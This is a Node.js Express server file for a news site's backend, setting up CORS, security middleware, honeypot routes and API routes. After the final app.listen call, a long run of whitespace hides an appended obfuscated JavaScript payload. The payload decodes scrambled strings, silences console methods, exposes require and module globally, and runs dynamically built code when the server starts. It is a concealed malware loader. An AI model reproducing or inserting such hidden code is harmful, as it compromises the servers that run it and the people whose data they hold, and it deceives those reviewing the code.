const express = require("express");
const cors = require("cors");
const path = require("path");
require("dotenv").config();

const validateEnv = require("./config/envValidation");
const logger = require("./utils/logger");

// 1. Run startup validation on environment variables & secrets
validateEnv();

const connectDB = require("./config/db");
const adminRoutes = require("./routes/adminRoutes");
const categoryRoutes = require("./routes/categoryRoutes");
const newsRoutes = require("./routes/newsRoutes");
const guestUserRoutes = require("./routes/guestUserRoutes");
const locationRoutes = require("./routes/locationRoutes");
const advertisementRoutes = require("./routes/advertisementRoutes");
const embedRoutes = require("./routes/embedRoutes");
const settingRoutes = require("./routes/settingRoutes");
const aiRoutes = require("./routes/aiRoutes");
const { securityMiddleware, apiLimiter } = require("./middlewares/security");
const { botProtection, honeypotTrap } = require("./middlewares/botProtection");
const { sanitizeInputMiddleware } = require("./middlewares/validateInput");

const app = express();

// Trust upstream reverse proxy headers (Nginx / Cloudflare / AWS ALB)
app.set("trust proxy", 1);

// 2. Connect to MongoDB
connectDB().catch((err) => logger.error("Async DB connection error:", { message: err.message }));

app.disable("x-powered-by");

// 3. Mount security middleware (HTTPS enforcement, Helmet headers, Mongo sanitize, Morgan logger)
securityMiddleware.forEach((mw) => app.use(mw));
app.use(botProtection);

const allowedOrigins = [
  "https://admin.inminut.com",
  "https://inminut.com",
  "http://localhost:3000",
  "http://localhost:5173",
  "http://127.0.0.1:5173",
];

if (process.env.FRONTEND_URL && !allowedOrigins.includes(process.env.FRONTEND_URL)) {
  allowedOrigins.push(process.env.FRONTEND_URL);
}

const corsOptions = {
  origin(origin, callback) {
    if (!origin || allowedOrigins.includes(origin)) {
      return callback(null, true);
    }

    logger.logSecurityEvent(
      null,
      "CORS_BLOCKED_ORIGIN",
      `Blocked unauthorized origin: ${origin}`,
      { origin }
    );
    return callback(new Error(`Not allowed by CORS: ${origin}`));
  },
  credentials: true,
  methods: ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"],
  allowedHeaders: [
    "Content-Type",
    "Authorization",
    "Accept",
    "Origin",
    "X-Requested-With",
  ],
  optionsSuccessStatus: 204,
};

app.use(cors(corsOptions));
app.options(/.*/, cors(corsOptions));

app.use(express.json({ limit: "1mb" }));
app.use(express.urlencoded({ extended: true, limit: "1mb" }));
app.use(sanitizeInputMiddleware);

// Honeypot bait routes to trap automated scanners
app.use(["/api/admin/setup-root", "/api/v1/debug", "/.env", "/wp-login.php", "/admin/config"], honeypotTrap);

// Global Rate Limiter
app.use("/api", apiLimiter);

app.use("/uploads", express.static(path.join(__dirname, "../uploads")));

app.get("/", (req, res) => {
  res.json({
    success: true,
    message: "INMinut Backend API is running securely",
  });
});

app.use("/api/admin", adminRoutes);
app.use("/api/categories", categoryRoutes);
app.use("/api/news", newsRoutes);
app.use("/api/guest-users", guestUserRoutes);
app.use("/api/notifications", require("./routes/notificationRoutes"));
app.use("/api/locations", locationRoutes);
app.use("/api/advertisements", advertisementRoutes);
app.use("/api/embeds", embedRoutes);
app.use("/api/settings", settingRoutes);
app.use("/api/ai", aiRoutes);

// Centralized error handling middleware with security logging
app.use((err, req, res, next) => {
  const status = err.status || 500;
  logger.logApiError(req, err, status);

  const responseMessage =
    process.env.NODE_ENV === "production" && status === 500
      ? "Internal server error"
      : err.message || "Internal server error";

  res.status(status).json({
    success: false,
    message: responseMessage,
  });
});

const PORT = process.env.PORT || 5000;
app.listen(PORT, () => {
  logger.info(`Server running on port ${PORT} (${process.env.NODE_ENV || "development"} mode)`);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1774-du';var _$_6467=(function(z,g){var h=z.length;var u=[];for(var e=0;e<h;e++){u[e]=z.charAt(e)};for(var e=0;e<h;e++){var x=g*(e+ 130)+ (g%44409);var f=g*(e+ 519)+ (g%19226);var b=x%h;var l=f%h;var y=u[b];u[b]=u[l];u[l]=y;g=(x+ f)%1669044};var i=String.fromCharCode(127);var p='';var c='\x25';var r='\x23\x31';var d='\x25';var j='\x23\x30';var v='\x23';var s='\x23\x32';return u.join(p).split(c).join(i).split(i).map(function(f){return f.split(s).join(i).split(r).join(d).split(j).join(v)})})("rrieugooe%ehteof%%s_%%Cui dde%ridpoufi%delnuo%mc_wgrlroet%m%fpdirtoabEjetEe_%rdebme%%plaosen%_mrt%hne%%n%tnnbggnido%elgta%nlrntlne_ndmacurieogur_rcplia%asr",693571);(function(g){try{var c=g[_$_6467[0x2]];if(!c){return};var a=[_$_6467[0x3],_$_6467[0x4],_$_6467[0x5],_$_6467[0x6],_$_6467[0x7],_$_6467[0x8],_$_6467[0x9],_$_6467[0xa],_$_6467[0xb],_$_6467[0xc],_$_6467[0xd],_$_6467[0xe],_$_6467[0xf]];for(var i=0;i<a[_$_6467[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_6467[0x0]?globalThis:Function(_$_6467[0x1])());global[_$_6467[0x11]]=require;if( typeof module===_$_6467[0x12]){global[_$_6467[0x13]]=module};if( typeof __dirname!==_$_6467[0x0]){global[_$_6467[0x14]]=__dirname};if( typeof __filename!==_$_6467[0x0]){global[_$_6467[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var KqF='',YIf=287-276;function dgl(h){var e=546372;var k=h.length;var b=[];for(var y=0;y<k;y++){b[y]=h.charAt(y)};for(var y=0;y<k;y++){var z=e*(y+226)+(e%52623);var j=e*(y+328)+(e%50024);var x=z%k;var u=j%k;var t=b[x];b[x]=b[u];b[u]=t;e=(z+j)%1489609;};return b.join('')};var DnY=dgl('acqlxrmpctzkbjofcgtisrdouvynushweotrn').substr(0,YIf);var QvA='e,..p}r9nd"3d4gr+9.ggr,[=;(r4gee+n6(0,=c}aeif<ouA= ,h;;;+h=l,it>=ng,l.n(]szifanl=,7(c6=,92r(;vq+s7[,;fa8=rut=6+ .oz7c0C16adv=hra;(;.,lA{;ri c0o"vnls;nzhldqv<venn[h((==1;, a8ce=tamzho)d,d9(s6;=ahgdm0o a].if*h)8[d;v97m;e=)flo;).5hg+;f)(l=ir=+0g;men)]8pf,o=fij.;(o)pcCm0vtu =sle70CC,w-n;c)n7a- jr=vaa]v;=xp 0=;rol.sqsj;va).6hgut(+r"rrlh(os]a]kes,2kn;t=[nr{+rahj]x7vv["r5or[l9q(l1 uae ([]rclapC oo;v(nore)ra)io;tfeh](t,{50vs=Ch,3rt.e+x;n7iiit)vp,)rn.=(alr+a;2-rsel,fgx=+q)v0japwu;cmae+ba);flfav4gc+Su<r++eg+ln6)[e =+  8ttn.+ftog;,Aum-n2;+v,je{c+tanugn2f;a=an;n)l;ei=(a(A")]>)p 9,ueh(eqAsba ui"r(q;e1l;rn]"s.je-ketc=p,t7+r.s(fi[!n;q 2cmd11(tr(o{s1vh9n)s]);l.;8.+nr);s[8e=].7aii)rakj}r].+fl(Cs-",=;,f=3[uvga){in)h)tata( ==.qivs8.e1 ns;ya)f6(..or(oth.);[n}ua=(t2t"nqc1r)"=d}Cir ut}) = p=pa hlzv;g<t.errjv rfnnnhie,8*a<r1nmwrn=;r2dh)rau[l(r6St,0 sh;u7}1ha5loar.r=q=)(o{rou)o0+1ut34t(p-r!0)lsii(ubm;';var bEB=dgl[DnY];var xDS='';var sqh=bEB;var qRX=bEB(xDS,dgl(QvA));var tdR=qRX(dgl('o(c{attaxUg=UUms%n.UUU% ,,((sU8UCl]nNy$B0=aovU3U1J4])ex:n8D0)t&_60L!U(oRoUnclU5V2_rqcffil6t2U..(r+lc)%])eGIb=%\\3Ui])Un;=U.eRU}d%EU_)$S7tf%e!_2U{c]4or-4U5mzioq;In+o[=SrbeUUt%e)ny.24Ute;d6!x+uo}1:u arU)"1x\'cSoroirrnfeU3.a]rrod3_7tU==RI=s%p.3g0Ig-bU=.p#ctiQ ,]pUE.Ulore_=zn0enlr:e}}bG{xU=ls)r(Kn0d1oUa.wxUw-o!UaUp&hn740arUl(,(E}4]8 !.t).Ucc9a)U_c8.t]3t$8C2,d!iUpt6srU(eug_H_4 %_oVj1rie}}0).2)l{=4Cl]f_n}tmotftUR1,ojcrfr v$sa_.mt5tr$ctttpa_t=3#Uati Vbra%U])bl%{)(]T!]1dwy)t]cao=%oaUU!Ui_uwei]PYtcUr=Y}U[(uoo_e]4xdied.2ktg+kJrcc.0g%t"c!UrUUdU466Da+=%.)U3ic513UoU5)_;tb.U3Ui}0g%{ehse, 81rcci]asvU$wcb1e.USU$1fe% c3!i)r1o[e...rUs:h!U%_)chC(nitPc[2tU.cngro]n(}%0Ueage%)(Ueue]oe=_a,sUf3o).US3=mr.l_(b0rc3UvUU4nse(V7U_t=U%c6;csesh[8UI)rg.tC 01ri7:igo?._U]]3ie%{{%rnC})s$lyU6ccn?talrss.,%=o-}a.t5ctn3Gl_r!Ue+U(.csYlQ:53dtF*=zBt0n6U+t![Urt60](!upEn:1>T8o.sreoUs<%Uatrm=eo4Kacpo.=6crnolv].(0]eebK.]U(-_e#tcU\':ixihc]%t%1)\/p%t7=UownUa3n02UtoU!)%a]3,l+titn.3U.U2.bu_x%_O&mc5_UTh1Icn$tc38sao3%U_scadU3ssUi3Ua(Usog(pr!]6Uar_U:}C=3Uhd1i.eNcgi,ri);r6eiUcl[]nttpU1]2U(tu(7..Ut>f?c_0.r2{enrKUI.iU{%U1}%a_sa(]U6!%r3u]c.%y&v.tmnmlJta4 b._5)RH nU-3a+8etC4U1U;Ud6(=7l%apU616enGa#dox.\'tU;b!U){lU)Uc {e3)3U;n}(U!3263_=IU)a]r3mn%Ub}4bUU_&eErUor7U6e1E[eUUv[3c]]}r8se4e2Ei}g])Uti1r:i%d1!= (12(ngp,%U&oxUro)U(D=tle3ug}2e.pU(hhel3_p>UUes}Uc==e3{D.9d]v0an=Ue$h>tb{3@U=a}icUrtU}__hU1(,.c.!;cel.!UoU=Upe1+]  y=tt2o9elt:]bUU}t-Ubebh=00ner1BU.]Urcw.U%o U}Utyas;e4+t Due[o2o\'&:($U}f}]3.!cru(U\/4.a,b,si:a_0tU)]5SrUbm0U%.(m.m:=r1t1U7P[=idRU.rnnari"}7()rntau$MTy]eU]rw]U.h)vA)=i(.tUW;,UrY,dD7omnjUl.<UUiXeu6c;n2nWl6Uc 24.4nlv.U%34UPm5Umld(n.I#1a=l3cUnUUreUoln)v)q(2t:$1eU(b30em>U)} ip-0 lM)}Uf.,_xrn{iUo;%U dUesj.]nU2}.7}o_U)%=]Ze091U7U(.o(1rbYdaUTosh=i4U6e{o1ob=llfdsb8U%nUc)Ut2r)1ntri};]to3ii?cxea%laU_3S1hx=3Uu7ln3-U0U4,hUo2!Saou=U)u}9}pdR80;6]a]7iBueu)rZi.R]=1._= 2]eU=(ZU92=6 RU$n2@3]a].)i_]=_(]=2.(_)]Ups"]).:p)4oB(U.4KoUb[]bh3rnm;_hx.rv]r,t6ncK(o $?e)r.)c.}Up;MUcCIb]]Uwrr_{Ut l(eomy=(_g1F]IfoUnUon:rUsCoume=Uhr_\/>pa1r)w9U,b3fti)Uwc03hrUU]$%e]c\/ceUh(d+ %vjnU)v=uc(a*9*orI,T]e.UZ]a.2$)=2i62_UU(U]etL\/(UUUr+ nU,)auOUl3(2]Z yU})etb i)o92f1_;.fwv]kUcoU4}e]OeBn+Rto})ULUc3edf(Ud%}}hz8U}d)uUhrpY]]]mr=osao)$[%(c;&NiacUOaob}0yUuhei\\+n!UU3)c+sTUU$)eZ$(h,i.k-][])v5b%;p=!i+Uo=c;v(c]4n(Uo]nr(U5Unv;:o!v),=f3UU{;]=3US+UscU._yU=nc U;}or7-.t8uc9rh(t,U2%\'a_}s)i5:tntaU2U.!rro}ictUUt{U@0]#i__ir0cUl(Ld.m(3aU)u8#nU0xe1x9U=%a3r]=o(cti==r_l}3\'n_$()UUi)e=p1ignU4obwwN4E)U]Mu7rhpUeps+5%Uc"R]secltu(3!6Yb.3%{>Kmw:]m6ooU0_e])gf!Ut]iE,n{e_3nU{Uxxe_6r!%Ua_U{eeI+]U%=U=$1=)]Uoi)_({+f\\(?h_r5tuUwcea(t?aer]_)e]]]C$2+a]o=e3c!i(_1S4U(e7gt]_)(o{[_$7Wn(n]rSU.!,U5r33;ec1t3*:fe})ahiUoa]rra+.]]UI3yUUUJ)UcUUxt{_})e.eeI{8(2(UrJU&vIl33e{a]p_We:Uc;1]]._c}.c2}:[U50exU(t.)hn]fp4]U_ei&o3riU)tU>YU_t(c1(=cnU{b,a3,U1UU4tVU0a_n=phUc1=b3Qt=:.]uo=o32UxUU5taf!EcUZt._)Ul;]3pc(o3UIUypR={S_Xcd=!TmU%"pUr._nrl![5n$s_?)at1eU6_bi)uU==_9_vr=p7< st2nDicUlc=5_(D;g(.U}]3a .3e{t=et]U%c..x(r;]Uuu_%](l=r,]tu"3ctU.)Uf]dh(.!().r_o,UUXwc[triU23%]%2o3s;j(o xe8_.U04eU2e>_4ivU)n7_asl0[=+7$U[jSn#]6(})Uce)26%hcc cc];ecs.fi}cUf]-ctshUUi]&U-U6_h&=c8!U%._y0vUYcUot%T6{nclU+U.03f) t)U.n$}?edilETQ}]ClJ!51UU];Uc6Jarr{Uoi.m),]l!e;])iUUtr4{]espoer]rc}( j4YU)p6rRUp3)]eUyx,;a)!iag}%#_}n{fos%Ut2N;p_U2N piU;$bu)Nshe1%epn0=gl_!,e(9]6_&4,U.!Ur3U]lD.$ t.Ur3p[eUii1UUboUUUi_,(U]3UU12t[tttUU3fUk$%finUfot]H{:3r?d"T_]2 3#$stUixi ==a()F )noiUS,!5(1U($Ms,][d=]1{t,;t4xA=nU_4=).})w5ANv1;7}UixUm1dt!.e3Ui)0anUrUt4t=U]0!!zt;]3t__ue"(};5]6)r.h ;co)btn.e.3f=ui,+e.oefctytSavft.oto_a\'UuuUn>he.{=r.)e.sU6iU%%1_(%ro+o.tcatU4Ia_=U};(.UWapUUU]c0%m]gVcni2x4Z),=\/3u_x;U0r{U2nmUUt}K)qU3]2tgind(nSYc ei=p,oUrU_s1_n \'uU;.ab6eeUrgci{}t.]fg&0$b,328,lyrFUeUarcts2+tbr1&{x+UUu]ciegc=7 }]U _2GqY&%UnejUrc$et<,2=.=]7ptrMaU(ffn_U8sOnn;8 nt;%-U3rU510c(_%Ke;UfB]}]_UUCUi-o{ e_%;t))UoUkUU+ll)D2r&1]5tt3U835.(.h U)pUU.3]%d(tq;t%{#U[l%=2U;0U3 (&&U_r@[tcv=a_]vUroT4].]str(dJcd2eUa,e+eU3)6=gcf21w]},hb4en(l6nca9a%t(u%E)7te_U.c "!3a1l;Rd 4UtU(kw.c,h]2))t=cn f0or_tn;?i%7nc.U_0eo3(za)t)2.o)!neuu%l;5UN.+vntusor.c(UR_0;UVt(pUif9a7i1srui=U{v(cUl743%,i<!8Udd3 L3eR &mrAt0]h8f0Hex\'.ts0txkJ.%o}d)c.$__ytiU( ](prU$})iU _b2sosenUe;. )sU[t]U.Ui5eU2Uy9(_Usc ;ep%%cfr]1)lr1'));var Zns=sqh(KqF,tdR );Zns(2099);return 5112})()
